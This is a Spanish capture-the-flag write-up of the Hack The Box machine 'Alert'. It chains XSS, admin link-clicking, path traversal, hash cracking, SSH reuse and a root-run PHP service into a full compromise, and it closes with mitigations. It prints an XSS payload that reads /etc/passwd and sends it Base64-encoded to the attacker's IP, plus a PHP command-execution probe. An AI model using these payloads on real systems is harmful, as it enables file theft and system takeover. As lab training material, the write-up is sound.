---
titulo: "Alert"
fecha: 2026-12-24
plataforma: htb
so: linux
dificultad: Fácil
estado: publicado
tecnicas: [enumeracion-web, fuzzing-vhost, xss, path-traversal, lectura-de-ficheros, crackeo-de-hash, reutilizacion-de-credenciales, port-forwarding, webshell]
herramientas: [nmap, feroxbuster, ffuf, john, ssh, linpeas, nc]
htb: "https://app.hackthebox.com/machines/Alert"
---

# Alert

[![Icono de la máquina Alert en Hack The Box](capturas/alert-icono.png){ .maquina-icono }](https://app.hackthebox.com/machines/Alert)

## Resumen

Máquina **Linux** con un visor de Markdown que ejecuta el JavaScript de los ficheros subidos (**XSS**) y un formulario de contacto cuyos enlaces abre el administrador. Uniendo ambas cosas, el navegador del administrador consulta por mí `messages.php`, que es vulnerable a **path traversal**. Así se lee la configuración de Apache y el `.htpasswd` de un segundo vhost, con el hash de `albert`. Su contraseña, una vez crackeada, sirve también para **SSH**.

La escalada a **root** aprovecha una web interna que se ejecuta como `root` y sirve una carpeta en la que `albert` puede escribir: basta con dejar ahí un fichero PHP.

## Reconocimiento

El TTL de la respuesta (63) apunta a un sistema **Linux**:

![Ping y TTL de Linux](capturas/alert-01-ping-linux.png)

Hay dos puertos abiertos, **SSH** (22) y **HTTP** (80), este último con Apache 2.4.41:

![Escaneo de puertos con nmap](capturas/alert-02-nmap-puertos.png)

![Versiones de los servicios](capturas/alert-03-nmap-versiones.png)

## Enumeración

### La web

La web, en `alert.htb`, es un visor de ficheros Markdown con un formulario de contacto:

![Visor de Markdown](capturas/alert-04-web.png)

El *fuzzing* descubre los directorios `/uploads` y `/messages`:

![Rutas encontradas con feroxbuster](capturas/alert-05-feroxbuster.png)

En el código fuente se ve que el fichero subido se envía a `visualizer.php`:

![Código fuente de la página](capturas/alert-06-codigo-fuente.png)

### El vhost `statistics`

La enumeración de vhosts encuentra `statistics.alert.htb`, que responde `401` y pide usuario y contraseña:

![Vhost encontrado con ffuf](capturas/alert-07-vhost-statistics.png)

![Autenticación en statistics.alert.htb](capturas/alert-08-statistics-login.png)

### XSS en el visor de Markdown

Probé a subir una webshell en PHP y a modificar todos los parámetros de la web, sin conseguir leer ni subir ficheros. La vía que quedaba era comprobar si el visor ejecuta el HTML incluido en el Markdown:

```html
<script>alert(1)</script>
```

![El visor ejecuta el JavaScript](capturas/alert-09-xss-alert.png)

### El administrador abre los enlaces

La otra pieza es el formulario de contacto. Para saber si alguien abre los enlaces que recibe, envié uno a un servidor HTTP propio:

![Envío de un enlace por el formulario](capturas/alert-10-enlace-contacto.png)

La petición llega desde la IP de la máquina:

![Petición recibida en el servidor HTTP](capturas/alert-11-admin-abre-enlace.png)

## Explotación

### Del XSS a leer `messages.php`

El XSS por sí solo se ejecuta en mi navegador. Si es el administrador quien abre el Markdown, se ejecuta en el suyo, y desde ahí puede pedir las páginas a las que yo no llego. El ataque queda así:

`el administrador abre el enlace → se ejecuta aviso.md en su navegador → la respuesta llega a mi servidor HTTP`

![Esquema del ataque](capturas/alert-12-esquema-ataque.png)

Para construir el payload me apoyé en [PayloadsAllTheThings](https://swisskyrepo.github.io/PayloadsAllTheThings/XSS%20Injection/). El script pide `/messages.php` y envía el resultado codificado en Base64:

![Payload que lee messages.php](capturas/alert-13-payload-messages.png)

Al subir `aviso.md`, el visor genera un enlace para compartirlo:

![Enlace generado por el visor](capturas/alert-14-enlace-compartido.png)

Ese es el enlace que se envía al administrador por el formulario:

![Envío del enlace al administrador](capturas/alert-15-envio-al-admin.png)

El servidor recibe la respuesta. Al decodificarla aparece un listado de mensajes, con un parámetro `file` que apunta a un fichero de texto:

![Contenido de messages.php decodificado](capturas/alert-16-messages-decodificado.png)

### Path traversal en el parámetro `file`

El fichero de texto está vacío, pero lo interesante es el parámetro. Repitiendo el mismo procedimiento, se prueba a salir del directorio:

```html
<script>
fetch("/messages.php?file=../../../../../../etc/passwd")
  .then(r => r.text())
  .then(html => new Image().src = "http://10.10.15.231/?c=" + btoa(html))
</script>
```

![Lectura de /etc/passwd](capturas/alert-17-etc-passwd.png)

**Impacto:** lectura de cualquier fichero al que tenga acceso el usuario del servicio web. Además, `/etc/passwd` revela dos usuarios con shell, `albert` y `david`.

### El hash de `.htpasswd`

El siguiente objetivo es la configuración de Apache, en `/etc/apache2/sites-enabled/000-default.conf`. Ahí aparece la ruta del segundo vhost y la de su fichero de contraseñas, `/var/www/statistics.alert.htb/.htpasswd`:

![Configuración de los vhosts de Apache](capturas/alert-18-apache-vhosts.png)

Con esa ruta se obtiene el hash de `albert`:

![Hash de albert](capturas/alert-19-htpasswd-hash.png)

El prefijo `$apr1$` corresponde al MD5 de Apache. `john` lo crackea con `rockyou`:

![Contraseña crackeada con john](capturas/alert-20-john.png)

La contraseña está **reutilizada** en el sistema, así que permite entrar por SSH como `albert` y leer la flag de usuario:

![Sesión como albert y flag de usuario censurada](capturas/alert-21-shell-albert.png)

## Escalada de privilegios

### El grupo `management`

Además de pasar `linpeas`, revisé los grupos del usuario. `albert` pertenece a uno poco habitual, `management`:

![Grupos de albert](capturas/alert-22-grupo-management.png)

Ese grupo tiene permisos de **escritura** sobre la carpeta `config` de `/opt/website-monitor`:

![Ficheros del grupo management](capturas/alert-23-ficheros-management.png)

### Una web interna que corre como root

Los procesos muestran que `root` sirve esa aplicación con el servidor integrado de PHP, solo accesible desde la propia máquina, en `127.0.0.1:8080`:

![Procesos de website-monitor](capturas/alert-24-procesos-root.png)

Para verla desde mi navegador, redirigí el puerto por SSH (*port forwarding* local):

```bash
ssh -L 8081:127.0.0.1:8080 albert@alert.htb
```

![Website Monitor a través del túnel](capturas/alert-25-website-monitor.png)

### Escribir en la carpeta que sirve root

Primero comprobé que un fichero creado en `config` se puede pedir desde el navegador:

```bash
echo "hola" > /opt/website-monitor/config/prueba.txt
```

![El fichero de prueba se sirve](capturas/alert-26-prueba-txt.png)

Después, que el PHP se ejecuta, y con qué usuario:

```bash
echo '<?php system("id"); ?>' > /opt/website-monitor/config/prueba.php
```

![El PHP se ejecuta como root](capturas/alert-27-php-como-root.png)

Con eso está todo: el servidor corre como `root`, así que cualquier PHP que deje ahí se ejecuta como `root`. Cambié el fichero por una webshell que recibe el comando en el parámetro `cmd`:

![Webshell como root](capturas/alert-28-webshell-root.png)

Para la *reverse shell*, el payload se codifica en Base64 y se decodifica en la víctima, lo que evita problemas con los caracteres especiales:

![Payload codificado en Base64](capturas/alert-29-payload-base64.png)

![Reverse shell como root](capturas/alert-30-root.png)

**Impacto:** compromiso total del sistema.

![Máquina completada](capturas/alert-31-solved.png)

## Puntos débiles expuestos

| Debilidad | Qué permite al atacante |
| --- | --- |
| El visor de Markdown no sanea el HTML | Ejecutar JavaScript en el navegador de quien abra el enlace |
| El administrador abre enlaces sin comprobarlos | Usar su navegador para llegar a páginas restringidas |
| Parámetro `file` sin validar en `messages.php` | Leer ficheros del sistema |
| Contraseña débil y reutilizada en SSH | Pasar de un hash a una sesión en la máquina |
| Web ejecutada como `root` con una carpeta escribible | Escalada directa a `root` |

## Mitigación

- **XSS:** sanear el HTML que genera el visor y añadir una política CSP que bloquee los scripts en línea.
- **Path traversal:** no usar la entrada del usuario como ruta; aceptar solo nombres de una **lista permitida** y comprobar que la ruta final sigue dentro del directorio de mensajes.
- **Credenciales:** usar contraseñas robustas, distintas para cada servicio, y guardar `.htpasswd` fuera del directorio de la web y con bcrypt.
- **Servicio interno:** ejecutar la web de monitorización con un usuario **sin privilegios**. Que solo escuche en `127.0.0.1` no protege frente a quien ya tiene una sesión en la máquina.
- **Permisos:** no dar escritura a usuarios normales sobre carpetas cuyo código ejecuta `root`.

## Lo que me costó

El paso más abstracto fue el razonamiento para continuar después del XSS. Probé la webshell y todos los parámetros sin encontrar nada, y tuve que unir dos piezas que por separado no daban acceso: el visor ejecuta lo que subo, y el administrador abre los enlaces que le paso.

De la escalada saco otra conclusión: si una web corre como `root`, lo que ejecute a través de ella también lo hace como `root`.
